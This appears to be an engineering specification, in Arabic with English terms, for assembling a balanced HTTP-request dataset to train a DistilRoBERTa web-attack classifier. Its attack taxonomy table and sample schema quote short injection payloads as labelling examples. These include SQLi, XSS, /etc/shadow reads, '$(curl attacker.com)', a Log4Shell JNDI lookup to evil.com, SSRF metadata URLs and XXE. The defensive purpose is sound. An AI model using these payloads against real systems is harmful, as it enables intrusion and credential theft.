# BaseeraSec — مواصفات ومعمارية بناء مجموعة بيانات أمن طلبات HTTP لنموذج DistilRoBERTa
## DISTILROBERTA HTTP REQUEST SECURITY DATASET SPECIFICATION (V1.0)

**المشروع:** منصة BaseeraSec — فحص أمان تطبيقات الويب  
**النموذج المستهدف:** `distilroberta_nazzoor` (HTTP Request Security Classifier)  
**الحالة:** وثيقة معمارية وتخطيطية رسمية (Specification & Planning Document)  
**المحرر:** مهندس تعلم آلي أول وباحث أمن سيبراني (Senior ML & Security Engineer)  
**تاريخ التوثيق:** نوفمبر 2026  

---

## 1. ملخص تنفيذي وإجابة مباشرة على الأسئلة الجوهرية الثلاثة

### السؤال الأول: من أين سنحصل على طلبات HTTP كاملة وموثوقة؟
سنحصل على طلبات HTTP الكاملة عبر استراتيجية تجميع متعددة المصادر (Multi-Source Triangulation Strategy) تجمع بين ثلاث فئات موثوقة ومثبتة:
1. **البيانات الحقيقية الواقعية من بيئات الإنتاج (Real-World Production WAF Logs):**
   - استخراج وتوسيع بيانات **ModSecurity Zenodo CRS** الموجودة محلياً في المشروع (30,000 معاملة فحص حقيقية من WAF لـ 32 يوماً)، وتصفية وتجميع 8,000 معاملة خبيثة كاملة ذات هياكل HTTP نقية مع Headers وBody وCookies.
2. **بيئات الاختبار والتطبيقات المعيارية المفتوحة (Benchmark & Ground-Truth DAST Environments):**
   - تسجيل حركة مرور HTTP معيارية حقيقية (Full Traffic Capture عبر Proxies مثل Burp/Mitmproxy) لتطبيقات ويب حديثة مفتوحة المصدر: **OWASP Juice Shop** (تطبيق Node.js/Angular/REST API حديث)، **DVWA** (تطبيق PHP كلاسيكي)، و**OWASP Benchmark**. توفر هذه التطبيقات أرضية صلبة لطلبات بنية Benign واقعية متطورة (JSON APIs، GraphQL، WebSockets، Multipart Forms) وهجمات حقيقية موثقة بدقة 100% دون أي التباس في الـ Ground Truth.
3. **المجموعات الأكاديمية والقياسية المفتوحة ذات الترخيص الحر:**
   - عينات منتقاة ومحققة من **CSIC 2010 HTTP Dataset** بعد تصفية الهجمات وتعديل Headers لتحديثها.
   - مجموعة **ECML/PKDD 2007 Discovery Challenge HTTP Dataset** المعتمدة أكاديمياً.
   - مجموعات اختبار الامتثال القياسي لمعايير HTTP بروتوكولياً (**RFC 7230 / RFC 9110 Test Suites** و W3C) للحصول على عينات Benign بروتوكولية دقيقة ومطابقة للمواصفات.

---

### السؤال الثاني: كيف نضمن التنوع وصحة الـ Labels وعدم وجود تسريب بين التدريب والاختبار؟
1. **صحة الـ Labels (Ground Truth Integrity):**
   - تطبيق قاعدة "تأكيد المصدر الثنائي" (Dual-Attestation Verification): كل طلب يتم تحديد تصنيفه بناءً على معرفة مسبقة ببيئة الاختبار (Deterministic Testbed Ground-Truth) أو عبر التحقق من سجل قواعد WAF (ModSecurity Rule ID / OWASP CRS Tagged Rule) ومطابقتها يدوياً/آلياً بقواعد Regex صارمة. لا نعتمد على تخمينات نماذج أخرى.
2. **التنوع الهيكلي والسلوكي (Structural & Behavioral Diversity):**
   - تغطية 5 طرق HTTP مختلفة (`GET`, `POST`, `PUT`, `DELETE`, `PATCH`).
   - تنويع أشكال الـ Payloads عبر أكثر من 8 فئات هجومية رئيسية (SQLi, XSS, CMDi, Path Traversal, SSRF, Auth/Session, Header/Smuggling, Deserialization/SSTI).
   - تنويع صيغ البيانات (`application/json`, `application/x-www-form-urlencoded`, `multipart/form-data`, `text/plain`, `application/xml`).
   - تنويع بيئات الخوادم والـ User-Agents (Mobile, Desktop, Modern Browsers, API Clients, CLI Tools).
3. **منع التسريب الجذري (Zero Data Leakage Protocol):**
   - **عزل على مستوى النطاق والمسار (Domain & Route-Level Isolation):** تقسيم التدريب والتحقق والاختبار (Train/Val/Test) لن يتم عشوائياً (Random Split)، بل بناءً على تجزئة التطبيقات والمجموعات (Domain/App-Group Split). على سبيل المثال: هجمات Juice Shop بالكامل تذهب إلى Test، بينما DVWA وZenodo تذهب إلى Train/Val، مما يمنع النموذج من حفظ قوالب المسارات (Route Memorization).
   - **فحص التطابق التام وشبه التام (Exact & Near-Duplicate Filtering):** تطبيق فحص التجزئة الصارم `SHA-256` للمتن الخام، ومقارنة `MinHash LSH` مع معامل تشابه Jaccard لا يتجاوز 0.80 لحذف الطلبات المتشابهة هيكلياً عبر التقسيمات.

---

### السؤال الثالث: هل يمكن الوصول إلى 20,000 عينة من البيانات الحالية والمصادر العامة، أم سنحتاج إلى إضافات، وما هي؟
**نعم، يمكن الوصول إلى 20,000 عينة عالية الجودة، ولكن بالاعتماد على توليفة مدروسة بدقة:**
- **من البيانات الحالية في المشروع:**
  - يتوفر حالياً في `datasets/phase_4_1_lightgbm/modsecurity_zenodo/extracted/` نحو 30,000 طلب WAF مسجل. بعد استبعاد الحمولات المبتورة وتصفية الحركات المتكررة وتطبيق اشتراطات اكتمال الـ HTTP Headers والـ Body، يمكن استخلاص **7,500 عينة خبيثة حقيقية متقدمة** من هذا المصدر وحده.
  - يتوفر في `datasets/phase_4_1_lightgbm/csic_2010/extracted/` آلاف الطلبات، ولكن بسبب تحيزه العالي ومساره الأحادي (`/tienda1/`)، يجب **تقييد الاعتماد عليه بحد أقصى 2,500 عينة سليمة (Benign) و 1,000 عينة خبيثة** لتجنب تسميم التنوع.
- **الفجوة الحقيقية التي نحتاج لإضافتها (The Gap):**
  - البيانات الحالية تعاني من عجز شديد في:
    1. **طلبات Benign الحديثة للـ APIs (REST/JSON):** نحتاج إلى **6,000 عينة Benign** من تطبيقات حديثة (سحب سجلات تشغيل واجهات برمجة التطبيقات وسجلات تصفح آمنة من OWASP Juice Shop و RFC Testbeds وبيئات محلية آمنة).
    2. **السلبيات الصعبة (Hard Negatives):** نحتاج إلى **1,500 عينة Benign معقدة** تحتوي على مصطلحات برمجية وكلمات SQL سليمة، وترميزات معقدة، وتوكنات طويلة.
    3. **هجمات حديثة نادرة في البيانات القديمة:** مثل SSRF، وHeader Injections، وSSTI، وRequest Smuggling (نحو **1,500 عينة خبيثة مستهدفة** من معايير فحص WAF مثل GoTestWAF و SecLists DAST captures).
- **الخلاصة:** الجمع بين المصادر الحالية بعد الفلترة الصارمة (11,000 عينة) والمصادر التكميلية المفتوحة والمسجلة من بيئات الاختبار المعيارية (9,000 عينة) يضمن الوصول بدقة إلى **20,000 عينة متوازنة، متنوعة، ونظيفة بنسبة 100%**.

---

## 2. النطاق والأهداف الهندسية (Target Scope & Objectives)

### 2.1 الأهداف الوظيفية
1. تدريب وتثبيت نموذج `DistilRoBERTa` ليصبح محللاً أمنياً لسياق طلبات HTTP الكاملة (**Full HTTP Request Security Classifier**).
2. تمكين النموذج من تحليل الروابط البينية بين حقول الطلب (Cross-Field Contextual Reasoning):
   - مثلاً: تحليل العلاقة بين `Content-Type` والـ `Body`.
   - التمييز بين المعاملات المشروعة في الـ `Path` والـ `Query Parameters` ومحتوى الـ `Cookies`.
   - كشف التناقضات وحقن الترويسات (Header Injections, Log4j patterns في `User-Agent` أو `X-Forwarded-For`).
3. الحفاظ التام على استقلالية النموذج (Zero Ensemble / No Voting) وعدم المساس بـ CodeBERT أو LightGBM V3.

### 2.2 مواصفات الحجم والتوزيع المستهدف
- **الحجم الكلي المستهدف:** 20,000 طلب HTTP كامل البنية.
- **التوزيع الأمني المستهدف:**
  - **BENIGN (سليم):** 10,000 عينة (50.0%) — منها 20% عينات سلبية صعبة (Hard Negatives).
  - **MALICIOUS (خبيث):** 10,000 عينة (50.0%) — موزعة على طيف الهجمات الشامل.
- **تقسيم المجموعات (Data Splitting):**
  - **Train (تدريب):** 14,000 عينة (70.0%).
  - **Validation (تحقق داخلي أثناء التدريب):** 3,000 عينة (15.0%).
  - **Test (اختبار تقييمي مستقل نهائي):** 3,000 عينة (15.0%).

---

## 3. تصنيف الهجمات المستهدفة وتوزيعها (Attack Taxonomy & Target Distribution)

لضمان عدم تحيز النموذج لفئة واحدة (مثل اقتصار الهجمات على SQLi أو XSS كما في النماذج السطحية)، يحدد الجدول التالي الفئات الهجومية المستهدفة ومصادرها ومواقع حقنها ونسبها من إجمالي العينات الخبيثة (10,000 عينة):

| رمز الفئة | اسم فئة الهجوم (Attack Category) | النسبة المستهدفة | عدد العينات | المكون المستهدف بالحقن (Injection Target Component) | أمثلة توضيحية |
| :--- | :--- | :---: | :---: | :--- | :--- |
| **ATK-SQLI** | SQL Injection (Classic, Blind, Time-based, JSON-based) | 20.0% | 2,000 | Query, Body, Headers (Cookie/Auth), JSON values | `' OR 1=1 --`, `{"user": "admin' AND (SELECT 1 FROM (SELECT SLEEP(5)))--"}` |
| **ATK-XSS** | Cross-Site Scripting (Reflected, Stored, DOM/Event, Polyglots) | 20.0% | 2,000 | Path, Query, Body, Referer, User-Agent | `<svg/onload=alert(1)>`, `javascript:/*--></title></style>alert(1)` |
| **ATK-TRAV** | Path Traversal / LFI / RFI | 15.0% | 1,500 | Path, Query, Body (Filename params) | `../../../../etc/passwd`, `..%252f..%252fwindows/win.ini`, `php://filter` |
| **ATK-CMDI** | Command Injection / Remote Code Execution (RCE) | 12.0% | 1,200 | Query, Body, Headers | `127.0.0.1; cat /etc/shadow`, `$(curl attacker.com)`, `| id` |
| **ATK-SSRF** | Server-Side Request Forgery | 8.0% | 800 | Query, JSON Body, Host, Webhook URLs | `http://169.254.169.254/latest/meta-data/`, `http://[::]:80/`, `gopher://` |
| **ATK-AUTH** | Auth & Session Tampering / JWT Abuse / Privilege Escalation | 8.0% | 800 | Authorization Header, Cookie, JSON Body | `Cookie: session=eyJhbGciOiJub25lIn0...`, admin flag manipulation |
| **ATK-HDR** | Header Injections / CR/LF / Smuggling / Log4Shell | 10.0% | 1,000 | Headers (`User-Agent`, `X-Forwarded-For`, `Transfer-Encoding`, `Host`) | `${jndi:ldap://evil.com/a}`, `CRLF (%0d%0aSet-Cookie: evil)`, `Transfer-Encoding: chunked` |
| **ATK-DESER** | Insecure Deserialization / SSTI / XXE Injection | 7.0% | 700 | Body (`Content-Type: application/xml`, JSON, YAML, Form) | `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`, `{{7*7}}` |
| **المجموع** | **إجمالي العينات الخبيثة (Malicious Pool)** | **100%** | **10,000** | عبر كافة مكونات طلب الـ HTTP | تغطية شاملة للهجمات المتقدمة الحديثة والتقليدية |

---

## 4. استراتيجية السلبيات الصعبة (Hard Negatives Strategy)

تعد السلبيات الصعبة حجر الزاوية لمنع انهيار النموذج في معدل الإنذارات الكاذبة (False Positive Collapse)، حيث أثبت التدقيق السابق لـ DistilRoBERTa أنه يصنف 73.3% من الطلبات السليمة كتهديدات لمجرد احتوائها على ترويسات تقنية أو أكواد.

تحدد المواصفات تخصيص **2,000 عينة سلبية صعبة** كجزء لا يتجزأ من مجموعة الـ 10,000 عينة السليمة، موزعة كالآتي:

1. **الاستعلامات والمدخلات البرمجية والتقنية المشروعة (Legitimate SQL & Code Terms) — 500 عينة:**
   - طلبات محركات بحث داخلية تتضمن كلمات حجز SQL مشروعة: `GET /search?q=SELECT+statement+tutorial+in+PostgreSQL`
   - مقالات تقنية ومشاركات منتدى مبرمجين ترسل أكواداً برمجية داخل الـ Body: `POST /api/posts {"content": "Use sudo systemctl restart nginx to fix error"}`
2. **واجهات البرمجة المعقدة وهياكل البيانات المتداخلة (Deep Nested JSON & Complex REST) — 500 عينة:**
   - طلبات JSON عميقة ببيانات حقيقية: `POST /checkout {"cart": [{"id": 104, "opts": {"tax": 0.05, "desc": "item with 'single quotes' and & symbols"}}], "billing": {"addr": "Apt #4/B"}}`
3. **المدخلات الغنية والنصوص المنسقة (Rich Text, HTML & Markdown Payloads) — 400 عينة:**
   - إرسال محتوى مدونات أو أنظمة CMS يحتوي على وسوم تنسيق HTML سليمة تماماً: `POST /blog/publish {"body": "<p>Welcome to our new <b>release</b>. Visit <a href='/about'>here</a></p>"}`
4. **الترويسات التقنية المعقدة ورموز المصادقة المشروعة (Complex Headers, UUIDs & JWTs) — 350 عينة:**
   - طلبات تتضمن توكنات JWT مشروعة مشفرة، وتواقيع OAuth، وهويات UUID معقدة، وترويسات تتبع موزعة مثل `X-B3-TraceId`, `W3C Traceparent`.
5. **الترميزات المزدوجة والحروف الخاصة المشروعة (Safe Encoded Entities & Punctuation) — 250 عينة:**
   - استعلامات تحتوي على فواصل منقوطة، وأقواس، ومحارف URL-encoded مشروعة: `GET /api/v1/filter?expr=(price>50)%3B(category=='books')`

---

## 5. مصفوفة تدقيق ومقارنة مصادر البيانات (Existing vs. Public Data Sources Audit)

يقارن الجدول التالي المصادر المتاحة محلياً وتلك المتاحة علنياً من حيث الحجم والموثوقية والعيوب:

| اسم المصدر (Data Source) | المرجع / الرابط / DOI | الترخيص (License) | الحجم المتاح | التوزيع الحالي (Benign / Malicious) | اكتمال بنية HTTP | اكتمال الـ Body | موثوقية الـ Labels | نقاط الضعف والمحاذير (Known Biases & Limitations) | القرار الهندسي |
| :--- | :--- | :--- | :--- | :--- | :--- | :--- | :--- | :--- | :--- |
| **ModSecurity Zenodo CRS Logs** (محلي) | Zenodo DOI: `10.5281/zenodo.10397750` | CC-BY 4.0 | ~30,000 معاملة خام | 0% Benign / 100% Malicious | كاملة (Audit Log Part A, B, C) | متوفر (Part C) بنسبة 60% | موثوقة جداً (سجلات WAF إنتاجية مفصلة بقواعد CRS) | أحادي الفئة تماماً (خبيث فقط). تكرار عالٍ لهجمات مسح الروبوتات والـ Scanners. | **اعتماد 7,500 عينة خبيثة منتقاة** بعد تصفية التكرارات وإلغاء الروبوتات السطحية. |
| **CSIC 2010 HTTP Dataset** (محلي) | CSIC Spanish Research Council | Open Academic | ~61,000 طلب | 60% Benign / 40% Malicious | طلبات HTTP كاملة | متوفر في طلبات POST | متوسطة (بيانات اصطناعية أكاديمية لتطبيق واحد) | تطبيق واحد فقط (`/tienda1/`). ترويسات قديمة (HTTP/1.1 من عام 2010). تسريب مسار شديد إذا استخدم كامل. | **تقييد الاعتماد بـ 2,500 Benign و 1,000 Malicious** مع تعديل ترويسات التتبع لمنع حفظ النطاق. |
| **OWASP Juice Shop DAST Logs** (توليد معتمد) | OWASP Foundation Official Repository | MIT License | غير محدود (بيئة فحص قياسية) | 50% Benign / 50% Malicious | كاملة وحديثة (HTTP/1.1, HTTP/2) | متوفر لكافة استدعاءات REST/JSON | مطلقة 100% (Ground Truth حتمي ومثبت بمسارات التطبيق) | يتطلب تشغيل الحاوية وتشغيل حركة مرور طبيعية وتوليد فحص DAST مسجل. | **اعتماد 4,000 عينة Benign و 1,500 عينة خبيثة** لتغطية REST APIs و JSON Payloads. |
| **DVWA & WebGoat Benchmark Captures** (عام) | OWASP & AppSec Benchmark | GPL-3.0 / Open Source | ~5,000 طلب | 40% Benign / 60% Malicious | كاملة | متوفر | موثوقة جداً (تطبيقات تدريب أمني معيارية) | تتركز في هجمات PHP الكلاسيكية (SQLi, XSS, CMDi, LFI). | **اعتماد 1,500 عينة خبيثة و 1,000 عينة Benign**. |
| **ECML/PKDD 2007 Challenge** (عام) | ECML Discovery Challenge | Research Free | ~50,000 طلب | 70% Benign / 30% Malicious | كاملة | متوفر | موثوقة ومراجعة أكاديمياً | بيانات قديمة تحتاج لتحديث الترويسات ومطابقتها للمتطلبات المعاصرة. | **اعتماد 1,000 عينة Benign مختارة**. |
| **RFC 7230/9110 Test Fixtures** (عام) | IETF / Python Requests / Curl Fixtures | MIT / Apache 2.0 | ~2,500 طلب | 100% Benign / 0% Malicious | كاملة بروتوكولياً | متوفر | دقيقة بروتوكولياً بنسبة 100% | صممت لاختبار محللات البروتوكول، ممتازة جداً كـ Hard Negatives للهياكل الغريبة. | **اعتماد 1,500 عينة Benign نقية للبروتوكول**. |

---

## 6. الهيكل الموحد والمخطط القياسي لعينات البيانات (Unified Data Schema & Annotations)

لضمان معالجة متسقة داخل خط أنابيب DistilRoBERTa، يتم توحيد كل طلب في بنية JSONL قياسية، تخزن النص الكامل الصريح (Raw Request) والمكونات المفككة مسبقاً (Parsed Components) والبيانات الوصفية والأمنية:

```json
{
  "sample_id": "BASEERA-HTTP-2026-001429",
  "source_id": "zenodo_modsec_crs_log_day04",
  "original_sample_id": "transaction-1698249012-8812",
  "threat_label": "MALICIOUS",
  "label_confidence": 1.0,
  "attack_categories": [
    "ATK-SQLI",
    "ATK-AUTH"
  ],
  "affected_components": [
    "query",
    "cookies"
  ],
  "evidence_spans": [
    {
      "component": "query",
      "start_char": 28,
      "end_char": 64,
      "payload_text": "admin' UNION SELECT 1,password FROM users--"
    }
  ],
  "http_metadata": {
    "protocol_version": "HTTP/1.1",
    "method": "POST",
    "host": "api.service.internal",
    "path": "/v1/auth/session/verify",
    "query_params": {
      "redirect": "admin' UNION SELECT 1,password FROM users--"
    },
    "headers": {
      "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/119.0",
      "Accept": "application/json",
      "Content-Type": "application/json",
      "Content-Length": "48"
    },
    "cookies": {
      "session_id": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.e30.fake_sig"
    },
    "body_raw": "{\"client_nonce\": \"9f8a8c1\", \"state\": \"active\"}",
    "content_type": "application/json"
  },
  "raw_http_full": "POST /v1/auth/session/verify?redirect=admin'+UNION+SELECT+1,password+FROM+users-- HTTP/1.1\r\nHost: api.service.internal\r\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/119.0\r\nAccept: application/json\r\nContent-Type: application/json\r\nContent-Length: 48\r\nCookie: session_id=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.e30.fake_sig\r\n\r\n{\"client_nonce\": \"9f8a8c1\", \"state\": \"active\"}",
  "token_length_estimate": 142,
  "provenance": {
    "ingestion_timestamp": "2026-11-28T16:00:00Z",
    "sanitization_applied": true,
    "pii_scrubbed": true
  }
}
```

---

## 7. هندسة موازنة الرموز وتقنية الاقتطاع السياقي (Token Budgeting & Structured Encoding)

كما أثبت التدقيق الفني في `DISTILROBERTA_SECURITY_SPECIALIZATION_AUDIT.md`، فإن الاقتطاع من النهاية التقليدي (Tail Truncation) يؤدي إلى "عمى أمني" كامل عن الحمولات المحقونة في الـ Body، بينما الاقتطاع العشوائي يشوه الترويسات.

لذا، تعتمد هذه المواصفات معيار **موازنة الرموز للمكونات مع الاقتطاع الرأسي والذيلي للـ Body (Component Token Budgeting with Head-Tail Body Preservation)** لضمان بقاء العينة ضمن سقف 512 رمز (Tokens) الخاص بنموذج DistilRoBERTa:

```
[METHOD] POST 
[PATH] /v1/auth/session/verify?redirect=admin'+UNION+SELECT... 
[HEADERS] host: api.service.internal | content-type: application/json ... 
[COOKIES] session_id=... 
[BODY] {"client_nonce": ... [TRUNCATED_IF_EXCEEDS] ... "state": "active"}
```

### موازنة الرموز التفصيلية (Token Budget Allotment):
1. **طريقة الطلب (`[METHOD]`):** بحد أقصى **8 رموز**.
2. **المسار والاستعلام (`[PATH]`):** بحد أقصى **128 رمزاً** (كافية لاستيعاب استعلامات SQLi و XSS و Path Traversal الطويلة في الـ Query).
3. **الترويسات (`[HEADERS]`):** بحد أقصى **96 رمزاً** (يتم التركيز على الترويسات الحساسة أمنياً مثل `Content-Type`, `Host`, `User-Agent`, `Referer`, `Authorization`).
4. **ملفات تعريف الارتباط (`[COOKIES]`):** بحد أقصى **48 رمزاً**.
5. **متن الطلب (`[BODY]`):** بحد أقصى **232 رمزاً** (باستخدام Head-Tail Truncation: 116 رمزاً من بداية المتن + 116 رمزاً من نهايته عند تجاوز الحد الأقصى).
- **المجموع الإجمالي:** **512 رمزاً** (أقصى سياق لمعمارية RoBERTa دون إهدار أو فقدان بيانات حساسة).

---

## 8. بروتوكول منع التسريب وفحص التكرار (Zero-Leakage & Deduplication Protocol)

لضمان أعلى معايير النزاهة العلمية وتجنب تكرار أخطاء LightGBM V2 السابقة:

1. **مرحلة التطهير والتجريد الأولي (Normalization & Canonicalization):**
   - إزالة الفراغات البيضاء الزائدة غير الهادفة (`trailing spaces`, `CRLF variations`).
   - تنميط ترتيب الترويسات القياسية لتجنب اعتبار التبديل الطفيف في الترتيب كعينة جديدة.
2. **فحص التكرار التام (Exact Duplicate Elimination):**
   - احتساب تجزئة `SHA-256` لمتن الطلب القياسي المعياري.
   - حذف أي طلب يتطابق تجزئياً بنسبة 100% مع طلب آخر ضمن نفس المصدر أو عبر المصادر المختلفة.
3. **فحص التكرار شبه التام (Near-Duplicate Detection via MinHash LSH):**
   - استخدام خوارزمية `MinHash` مع 128 دالة تجزئة ومحاذاة الشنغلز (Character 5-grams).
   - وضع عتبة تشابه جاكارد صارمة ($Jaccard \ge 0.80$): عند وجود طلبين بنفس المسار والترويسات واختلاف طفيف في قيمة بارامتر عشوائي (مثل `timestamp` أو `nonce`)، يُحفظ طلب واحد فقط ويُحذف المكرر.
4. **استراتيجية التجزئة المعزولة (Domain & Endpoint Holdout Split):**
   - يُمنع منعاً باتاً التجزئة العشوائية على مستوى العينات الفردية.
   - يُقسم مسار الطلبات بحيث لا تظهر أي نقطة نهاية (Endpoint / URI Route) أو نطاق (Domain) موجود في مجموعة الاختبار (`Test Split`) داخل مجموعة التدريب (`Train Split`).
   - هذا يضمن اختبار قدرة النموذج على **التعميم الدلالي (Semantic Generalization)** وليس حفظ بنية المسارات.

---

## 9. معايير الخصوصية والتطهير الأمني (Privacy & Ethical Sanitization)

نظراً لأن بعض البيانات مستقاة من سجلات WAF إنتاجية حقيقية (ModSecurity Zenodo)، يُلزم بروتوكول التجهيز بتطبيق قواعد التطهير التالية قبل إضافة أي عينة إلى المجموعة:
1. **تطهير الهويات وعناوين IP (IP & Network Masking):**
   - استبدال كافة عناوين IPv4 الحقيقية بعناوين شبكة افتراضية مخصصة للتوثيق (`192.0.2.0/24` أو `198.51.100.0/24` وفقاً لـ RFC 5737).
2. **تطهير كلمات المرور والتوكنات الحقيقية (Credential & Token Scrubbing):**
   - فحص وتشفير أو تعمية أي حقول حساسة (مثل `password`, `passwd`, `api_key`, `secret`, `access_token`) بقيم تجريبية وهمية متجانسة البنية مثل: `Bearer redacted_token_hash_ab739c...`.
3. **تطهير البيانات الشخصية (PII Scrubbing):**
   - استبدال أرقام الهواتف وبطاقات الائتمان وعناوين البريد الإلكتروني الحقيقية برؤوس وعلامات اصطلاحية قياسية (`user@example.com`, `+1-555-0100`).
4. **الالتزام الأخلاقي (Ethical Ingestion):**
   - عدم استخدام أي تقنيات سحب عشوائي غير مصرح بها على الإنترنت.
   - الاعتماد حصراً على مجموعات بيانات منشورة برخص مفتوحة (Open Access / Research) أو بيئات مخبرية مملوكة ومعتمدة.

---

## 10. خطة التنفيذ الميداني وجدولة جمع البيانات (Execution Plan & Milestones)

| المرحلة (Stage) | اسم المهمة الفنية | المدخلات والبيئات | المخرجات المتوقعة | معيار الاكتمال والتحقق (Gate Check) |
| :---: | :--- | :--- | :--- | :--- |
| **المرحلة 1** | استخراج وتصفية بيانات Zenodo WAF و CSIC المحلية | `datasets/phase_4_1_lightgbm/` | 7,500 عينة خبيثة + 3,500 عينة سليمة أولية | اكتمال بنية HTTP بنسبة 100% وخلوها من الأخطاء التنسيقية. |
| **المرحلة 2** | جمع عينات DAST وتطبيقات الويب الحديثة (Juice Shop / DVWA) | حاويات Docker محلية معزولة + Proxy Logger | 4,000 عينة Benign حديثة + 2,500 عينة خبيثة DAST | تأكيد صحة الـ Labels ومطابقة مسارات التطبيقات بنسبة 100%. |
| **المرحلة 3** | جمع وتوليد عينات السلبيات الصعبة (Hard Negatives Pipeline) | سكريبت استخلاص المعايير + مدخلات كود وبرمجة حقيقية | 2,000 عينة سلبية صعبة محققة يدوياً وآلياً | فحص عدم وجود أي ثغرات خبيثة داخل العينات السليمة الصعبة ($Recall_{malicious} = 0$). |
| **المرحلة 4** | التطهير الأمني وإلغاء التكرار وإعادة الموازنة | السجلات الخام المجمعة | مجموعة نقية من 20,000 عينة مفهرسة | نسبة التكرار التام $0\%$ ونسبة التشابه المفرط $0\%$. |
| **المرحلة 5** | التقسيم الهيكلي وإنشاء المانيفست النهائي (Manifest Generation) | 20,000 عينة معيارية | `train.jsonl`, `val.jsonl`, `test.jsonl` + `manifest.json` | عزل المسارات والنطاقات بنسبة 100% بين المجموعات. |

---

## 11. معايير القبول والرفض للمجموعة النهائية (Acceptance & Rejection Criteria)

لن يتم اعتماد مجموعة البيانات كصالحة لتدريب DistilRoBERTa إلا إذا اجتازت كافة البوابات الرقابية التالية:

- [ ] **بوابة الحجم والتركيب:** إجمالي العينات لا يقل عن 20,000 عينة، بنسبة Benign/Malicious تقع بين 48% و 52%.
- [ ] **بوابة السلبيات الصعبة:** لا يقل عدد عينات الـ Hard Negatives المحققة عن 10% من إجمالي المجموعة (2,000 عينة كحد أدنى).
- [ ] **بوابة التنوع الهجومي:** تمثيل كافة الفئات الهجومية الثمانية (SQLi, XSS, CMDi, Path Traversal, SSRF, Auth, Header/Smuggling, Deserialization) بحيث لا تقل أصغر فئة عن 700 عينة.
- [ ] **بوابة التسريب الصفري:** نسبة التكرار التام (Exact Duplicates) صفر مطلق ($0\%$)، وعدم اشتراك أي مسار أو نطاق مخصص للاختبار داخل مجموعة التدريب.
- [ ] **بوابة سلامة الرموز:** كافة العينات قابلة للترميز عبر `distilroberta-base` Tokenizer دون أخطاء، ولا يتجاوز أي تمثيل بعد الاقتطاع سقف 512 رمزاً.
- [ ] **بوابة التطهير الأمني:** فحص عشوائي لـ 500 عينة للتأكد من خلوها تماماً من أي عناوين IP حقيقية أو كلمات مرور أو مفاتيح سرية غير مطهرة.

---
**نهاية وثيقة المواصفات الهندسية**
